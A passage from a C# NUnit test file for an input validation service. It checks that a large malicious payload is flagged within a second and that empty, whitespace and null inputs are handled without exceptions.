            var containsMalicious = _validationService.ContainsMaliciousContent(largePayload);
            stopwatch.Stop();
            
            // Assert
            Assert.That(isValid, Is.False, "Large malicious payload should be detected");
            Assert.That(containsMalicious, Is.True, "Malicious content should be flagged");
            Assert.That(stopwatch.ElapsedMilliseconds, Is.LessThan(1000), "Validation should complete within 1 second");
        }

        [Test]
        [Category("EdgeCases")]
        public void TestEmptyAndNullInputs_ShouldBeHandledGracefully()
        {
            // Arrange
            string[] edgeCaseInputs = { "", " ", "   ", null! };
            
            // Act & Assert
            foreach (var input in edgeCaseInputs)
            {
                Assert.DoesNotThrow(() => {
                    var isValid = _validationService!.IsValidInput(input);
                    var containsMalicious = _validationService.ContainsMaliciousContent(input);
                }, $"Should handle edge case gracefully: '{input}'");
            }
        }

        #endregion
    }
}